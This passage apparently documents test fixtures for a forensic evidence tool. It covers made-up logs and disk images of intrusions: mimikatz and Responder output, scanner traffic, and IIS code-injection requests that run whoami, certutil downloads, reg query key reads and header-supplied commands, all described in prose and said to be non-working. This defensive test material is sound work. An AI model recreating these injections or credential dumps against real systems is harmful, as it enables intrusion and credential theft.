the field names of Falco, auditd and ECS. Its outputs hold accounts, a hash, a password, a token,
hosts and addresses, all made up, for the exposure to find. Its lines are fragments on variables
and documentation addresses, and no script in it works as written. `tooling` is what an agent left
on two hosts it reached: on a Windows host, the script that brought its tools, a renamed binary that
holds the addresses of mimikatz as UTF-16, the script `Invoke-Mimikatz.ps1`, and what mimikatz and
AdFind printed; on a Linux host, the script that ran Responder and `ssh -v`, and what each printed.
Its banners and author lines carry the addresses as the tools print them; its accounts, hashes and
hosts are made up, on documentation addresses.

`weblog` is what the web servers of a scanned site recorded, and nothing else: an access log in the
combined format nginx writes and a log in the W3C extended format IIS writes, with its directive
lines and a `+` for each space. Visitors ask for pages: a browser, a search crawler and a monitor,
with an occasional page that is not there. One scanning client asks, in order, with Nmap's service
probes and its scripting engine, with ffuf through a wordlist of ordinary names that misses more
than thirty of them in one minute, with a headless Chromium, with the page fetch of Claude Code and
with curl, each sending the user agent its own source fixes. The IIS log holds a few requests of
the same tools from the same client. Its addresses are documentation addresses, its hosts are under
`example.com` but for the sites Nmap and Claude Code name in their own user agents, and no request
carries a payload.

`nemesiis` is what an IIS server kept of requests that inject code, in one folder: a log in the
W3C extended format, the error log of HTTP.sys and five files the requests had the server
write. Each code has the lines `docs/research/nemesiis/injected-code.md` sets out: the lines
that close the method the path stands in, the statements, and the lines that open the method
again. The log holds visitors and four clients. One sends a marker at three component folders
in two seconds, with a user agent that names a proof of concept, and is answered 404 twice and
200 once. One sends a marker joined of pieces, with a token after the comment mark. One sends,
with no user agent: code that starts `whoami.exe` and `hostname.exe`; twice, a POST whose code
runs what a field of the form holds and keeps what it puts out in a file, and a GET whose code
writes that file into the response; code that reads the keys the runtime generated from its
field; code that reads them with `reg query`; code that fetches a file with `certutil`; a
download written without a slash; code that runs what the header `X-Cmd` holds, three times,
each with a token of its own before the colon; and an encoded command of PowerShell. One
echoes a marker and lists processes, connections and accounts. No code holds a slash or an
angle bracket of its own: each is written as `Chr(47)` or `Chr(62)`, and a path of a file with
`/` for each backslash. Each path holds the line separator and the curly quotation marks as
the server decodes them, and `+` for each space. The generated source, the preservation file
and a file of the shape of an assembly hold the path of the first POST, the source with a
backslash for each slash; the assembly is none: an `MZ` header, the signature `BSJB`, a few
names and six user strings, each with its length. Two files hold what the commands put out.
The error log names its fields as Windows Server 2025 does and holds a connection that timed
out, four requests HTTP.sys refused, three of them with code the access log holds too and one
with code no other file holds, each as the client sent it, with `%u` before the number of each
character, and one request a worker process abandoned, whose code stops the worker. No request
works as written: each lacks the session token and the query the flaw needs, is far shorter
than the flaw needs, has three of the seven or eight steps of its traversal and names a
component folder that does not exist. Its addresses are documentation addresses, and its
accounts and hosts are made up. `scripts/nemesiis.py` writes the folder and its times.

`linux.img.gz` and `windows.img.gz` are images. The first is one ext4 volume of 1 MiB with no
partition table, which holds the `linux` fixture in `/srv/work`, each file made at the time in its
name and last modified three seconds on, and two folders of dropped files, `/home/alice/drop` and
`/home/bob/drop`. `enum.sh` there was last modified in 2025 and made on the volume in 2026.
`windows.img.gz` is one NTFS volume of 2 MiB, which holds the `tooling` fixture in its root, each
file with the times of when the image was built. `scripts/image.sh` builds both with the tools the
fixtures of gomount are built with: the first with `mke2fs` and `debugfs` of e2fsprogs, the second
with `mkntfs` and `ntfscp` of ntfs-3g. `evidencetest.Image` unpacks an image for a test, and
`evidencetest.Disk` puts volumes behind a master boot record, so that a test has a disk with a
volume of no file system and one that is damaged. A test makes a collection of UAC as a tar, a
gzipped tar and a zip. `lvm.img.gz` is the fixture of that name of gomount 0.4.1,
`fsx/testdata/lvm.img.gz`, copied byte for byte: a disk with the volume group `vg0`, whose logical
volume `root` holds an ext4 file system and whose `stripey` holds none.

- `.gitattributes` marks every `testdata` path `-text`, so a checkout never converts them.
- `.gitignore`, `.editorconfig`, `.yamllint`, `.gitleaks.toml` and the fixer hooks leave `testdata` alone.
- A checkout does not keep modified times, so `<fixture>.times.json` states one per file and
  `evidencetest.Copy` applies it. Each is three seconds after the file-name timestamp, where the
  name has one, so the two never coincide in a golden file.
